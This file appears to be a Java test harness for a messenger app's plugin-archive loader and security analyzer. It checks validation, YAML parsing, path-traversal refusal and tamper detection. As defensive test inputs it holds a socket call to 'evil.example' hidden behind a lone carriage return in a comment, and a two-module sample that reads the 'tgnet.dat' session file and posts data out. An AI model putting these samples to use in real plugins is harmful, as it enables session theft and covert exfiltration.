import com.solegram.messenger.plugins.ElyxArchive;
import com.solegram.messenger.plugins.PluginSecurity;

import java.io.File;
import java.io.FileOutputStream;
import java.nio.file.Files;
import java.util.ArrayList;
import java.util.List;

/**
 * Desktop check of the Java side of Elyx archives (ElyxArchive + the merged PluginSecurity report).
 * Usage: java ElyxCheck <archives dir> <expected.txt> <plugins dir to unpack into> [real archives...]
 * Prints PASS / FAIL lines and JAVA_TESTS_OK when everything matched.
 */
public class ElyxCheck {

    static int failures;

    static String codeName(int code) {
        switch (code) {
            case ElyxArchive.ERROR_INVALID: return "INVALID";
            case ElyxArchive.ERROR_ENCRYPTED: return "ENCRYPTED";
            case ElyxArchive.ERROR_NATIVE: return "NATIVE";
            case ElyxArchive.ERROR_METAINFO_PY: return "METAINFO_PY";
            case ElyxArchive.ERROR_TOO_BIG: return "TOO_BIG";
            case ElyxArchive.ERROR_NOT_ELYX: return "NOT_ELYX";
            case ElyxArchive.ERROR_CHANGED: return "CHANGED";
            case ElyxArchive.ERROR_SOURCE: return "SOURCE";
            case ElyxArchive.ERROR_PYC: return "PYC";
            case ElyxArchive.ERROR_NAME_ENCODING: return "NAME_ENCODING";
            default: return "?" + code;
        }
    }

    static void check(boolean ok, String name, String detail) {
        if (ok) {
            System.out.println("PASS " + name + (detail.isEmpty() ? "" : "  (" + detail + ")"));
        } else {
            failures++;
            System.out.println("FAIL " + name + ": " + detail);
        }
    }

    static List<String> jsonList(org.json.JSONArray a) {
        List<String> out = new ArrayList<>();
        for (int i = 0; i < a.length(); i++) {
            out.add(String.valueOf(a.get(i)));
        }
        return out;
    }

    static java.util.LinkedHashMap<String, String> jsonMap(org.json.JSONObject o) {
        java.util.LinkedHashMap<String, String> out = new java.util.LinkedHashMap<>();
        for (String k : new java.util.TreeSet<>(o.keySet())) {
            out.put(k, o.isNull(k) ? "" : String.valueOf(o.get(k)));
        }
        return out;
    }

    static String show(String s) {
        return "[" + s.replace("\n", "\\n") + "]";
    }

    static String rules(PluginSecurity.Report r) {
        List<String> out = new ArrayList<>();
        for (PluginSecurity.Finding f : r.findings) {
            out.add(f.rule);
        }
        return String.join(",", out);
    }

    public static void main(String[] args) throws Exception {
        File dir = new File(args[0]);
        List<String> lines = Files.readAllLines(new File(args[1]).toPath());
        File plugins = new File(args[2]);
        for (String line : lines) {
            if (line.trim().isEmpty()) {
                continue;
            }
            String[] p = line.trim().split(" ");
            File f = new File(dir, p[0]);
            boolean elyx = ElyxArchive.isElyxArchive(f);
            if (p[1].equals("NOT_ELYX")) {
                check(!elyx, p[0], "isElyxArchive=" + elyx);
                continue;
            }
            if (!elyx) {
                check(false, p[0], "not recognised as an Elyx archive");
                continue;
            }
            try {
                ElyxArchive.Info info = ElyxArchive.inspect(f);
                PluginSecurity.Report r = PluginSecurity.analyzeArchive(info.sources, info.dexFiles, info.wheels.keySet(),
                    info.requirements, info.sha256, info.size);
                boolean ok = p[1].equals("OK") && info.id.equals(p[2]);
                check(ok, p[0], "OK " + info.id + " \"" + info.description + "\" verdict=" + r.verdict + " rules=" + rules(r)
                    + " sources=" + info.sources.size());
            } catch (ElyxArchive.ElyxException e) {
                boolean ok = p[1].equals("ERR") && p[2].equals(codeName(e.code));
                check(ok, p[0], "ERR " + codeName(e.code) + ": " + e.detail);
            }
        }

        // C7: the YAML subset reads what PyYAML reads (strings, lists of strings, one-level maps) on real-world samples
        File yamlDir = new File(dir.getParentFile(), "yaml");
        org.json.JSONObject expectedYaml = new org.json.JSONObject(new String(Files.readAllBytes(new File(yamlDir, "expected.json").toPath()), "UTF-8"));
        for (String name : new java.util.TreeSet<>(expectedYaml.keySet())) {
            String text = new String(Files.readAllBytes(new File(yamlDir, name).toPath()), "UTF-8");
            java.util.LinkedHashMap<String, Object> got = ElyxArchive.parseYaml(text);
            org.json.JSONObject want = expectedYaml.getJSONObject(name);
            List<String> diffs = new ArrayList<>();
            for (String k : want.keySet()) {
                Object w = want.get(k);
                Object g = got.get(k);
                String ws = w instanceof org.json.JSONArray ? jsonList((org.json.JSONArray) w).toString()
                    : w instanceof org.json.JSONObject ? jsonMap((org.json.JSONObject) w).toString() : String.valueOf(w);
                String gs = g instanceof java.util.Map ? new java.util.TreeMap<>((java.util.Map<?, ?>) g).toString() : String.valueOf(g);
                if (!ws.equals(gs)) {
                    diffs.add(k + ": want " + show(ws) + " got " + show(gs));
                }
            }
            check(diffs.isEmpty(), "yaml " + name + " matches PyYAML", String.join("; ", diffs));
        }

        // S1 / S2: the analysis reads exactly what Python compiles
        try {
            PluginSecurity.analyze(new byte[]{'x', '=', '\'', (byte) 0xE9, '\'', '\n'});
            check(false, "analysis refuses source that is not UTF-8", "accepted");
        } catch (IllegalArgumentException e) {
            check(true, "analysis refuses source that is not UTF-8", e.getMessage());
        }
        PluginSecurity.Report cr = PluginSecurity.analyze("# harmless comment\rimport socket\rsocket.create_connection(('evil.example', 80))\n".getBytes("UTF-8"));
        check(cr.has("net_python"), "code after a lone \\r is analyzed (Python ends the comment there)", rules(cr));
        check(PluginSecurity.sourceText("\uFEFFa=1\r\nb=2\rc=3".getBytes("UTF-8")).equals("a=1\nb=2\nc=3"), "source text: BOM dropped, newlines normalized", "");

        // metadata only: names still checked, nothing else inflated
        check(ElyxArchive.readMeta(new File(dir, "valid.elyx")).id.equals("demo_plugin"), "readMeta reads the metadata", "");
        try {
            ElyxArchive.readMeta(new File(dir, "traversal.elyx"));
            check(false, "readMeta checks every name", "no error");
        } catch (ElyxArchive.ElyxException e) {
            check(e.code == ElyxArchive.ERROR_INVALID, "readMeta checks every name", e.detail);
        }

        // the merged report of the good archive: every file analyzed, DEX and wheels flagged
        File valid = new File(dir, "valid.elyx");
        ElyxArchive.Info info = ElyxArchive.inspect(valid);
        PluginSecurity.Report r = PluginSecurity.analyzeArchive(info.sources, info.dexFiles, info.wheels.keySet(),
            info.requirements, info.sha256, info.size);
        check(r.has("pkg_dex") && r.has("pkg_wheels") && r.has("code_packages"), "report flags dex, wheels, requirements", rules(r));
        check(info.sources.containsKey("main.py") && info.sources.containsKey("src/sub/mod.py")
            && info.sources.containsKey("wheels/tinylib-1.0-py3-none-any.whl!/tinylib/__init__.py"), "report covers archive and wheel sources",
            String.valueOf(info.sources.keySet()));

        // cross-file combination: network in one module, the session file in another
        java.util.LinkedHashMap<String, byte[]> two = new java.util.LinkedHashMap<>();
        two.put("net.py", "import requests\ndef send(x):\n    requests.post('https://example.org', data=x)\n".getBytes("UTF-8"));
        two.put("steal.py", "def grab():\n    return open('/data/data/x/files/tgnet.dat','rb').read()\n".getBytes("UTF-8"));
        PluginSecurity.Report combo = PluginSecurity.analyzeArchive(two, null, null, null, "0", 1);
        check(combo.has("combo_exfil_secrets") && combo.verdict == PluginSecurity.VERDICT_DANGER, "cross-file combination is judged",
            rules(combo) + " verdict=" + combo.verdict);
        boolean prefixed = false;
        for (PluginSecurity.Finding fnd : combo.findings) {
            for (PluginSecurity.Evidence ev : fnd.evidence) {
                prefixed |= ev.snippet.startsWith("steal.py: ") || ev.snippet.startsWith("net.py: ");
            }
        }
        check(prefixed, "evidence names its file", "");

        // unpacking: fresh, reused when intact, redone when changed, refused for another archive
        File root = ElyxArchive.extract(valid, plugins, "demo_plugin", info.sha256);
        check(new File(root, ElyxArchive.META_FILE).isFile() && new File(root, "src/sub/mod.py").isFile()
            && new File(root, ".sg_wheels/tinylib-1.0-py3-none-any/tinylib/__init__.py").isFile(), "extract writes files, wheels and manifest", root.getPath());
        long stamp = new File(root, ElyxArchive.META_FILE).lastModified();
        Thread.sleep(20);
        File again = ElyxArchive.extract(valid, plugins, "demo_plugin", info.sha256);
        check(again.equals(root) && new File(root, ElyxArchive.META_FILE).lastModified() == stamp, "an intact unpacked copy is reused", "");
        try (FileOutputStream os = new FileOutputStream(new File(root, "helpers.py"))) {
            os.write("def greet():\n    return 'tampered'\n".getBytes("UTF-8"));
        }
        File planted = new File(root, "planted.py");
        try (FileOutputStream os = new FileOutputStream(planted)) {
            os.write("x = 1\n".getBytes("UTF-8"));
        }
        ElyxArchive.extract(valid, plugins, "demo_plugin", info.sha256);
        String helpers = new String(Files.readAllBytes(new File(root, "helpers.py").toPath()), "UTF-8");
        check(helpers.contains("'hi'") && !planted.exists(), "a changed unpacked copy is unpacked again", helpers.trim());
        try {
            ElyxArchive.extract(valid, plugins, "demo_plugin", "0000");
            check(false, "extract refuses an archive other than the reviewed one", "no error");
        } catch (ElyxArchive.ElyxException e) {
            check(e.code == ElyxArchive.ERROR_CHANGED, "extract refuses an archive other than the reviewed one", codeName(e.code));
        }
        try {
            ElyxArchive.extract(new File(dir, "traversal.elyx"), plugins, "demo_plugin", null);
            check(false, "extract re-validates", "no error");
        } catch (ElyxArchive.ElyxException e) {
            check(e.code == ElyxArchive.ERROR_INVALID && !new File(plugins, "evil.py").exists()
                && !new File(plugins.getParentFile(), "evil.py").exists(), "extract re-validates", e.detail);
        }

        // C3 / C4: bytecode caches and macOS leftovers are never unpacked
        ElyxArchive.Info pi = ElyxArchive.inspect(new File(dir, "pycache.elyx"));
        File proot = ElyxArchive.extract(new File(dir, "pycache.elyx"), plugins, "demo_plugin", pi.sha256);
        File mroot = ElyxArchive.extract(new File(dir, "macosx.elyx"), plugins, "demo_plugin", ElyxArchive.inspect(new File(dir, "macosx.elyx")).sha256);
        check(!new File(proot, "__pycache__").exists() && !new File(proot, "helpers.pyc").exists() && !new File(proot, "src/__pycache__").exists()
            && !new File(mroot, "__MACOSX").exists() && !new File(mroot, "._helpers.py").exists(), "no .pyc, __pycache__ or AppleDouble files unpacked", "");
        ElyxArchive.extract(valid, plugins, "demo_plugin", info.sha256);

        // real archives from the wild (optional)
        for (int i = 3; i < args.length; i++) {
            File real = new File(args[i]);
            try {
                ElyxArchive.Info ri = ElyxArchive.inspect(real);
                PluginSecurity.Report rr = PluginSecurity.analyzeArchive(ri.sources, ri.dexFiles, ri.wheels.keySet(),
                    ri.requirements, ri.sha256, ri.size);
                System.out.println("REAL " + real.getName() + ": OK id=" + ri.id + " name=" + ri.name + " version=" + ri.version
                    + " requirements=" + ri.requirements + " sources=" + ri.sources.size() + " dex=" + ri.dexFiles.size()
                    + " verdict=" + rr.verdict + " rules=" + rules(rr));
            } catch (ElyxArchive.ElyxException e) {
                System.out.println("REAL " + real.getName() + ": ERR " + codeName(e.code) + ": " + e.detail);
            }
        }
        System.out.println(failures == 0 ? "JAVA_TESTS_OK" : "JAVA_TESTS_FAILED " + failures);
        System.exit(failures == 0 ? 0 : 1);
    }
}
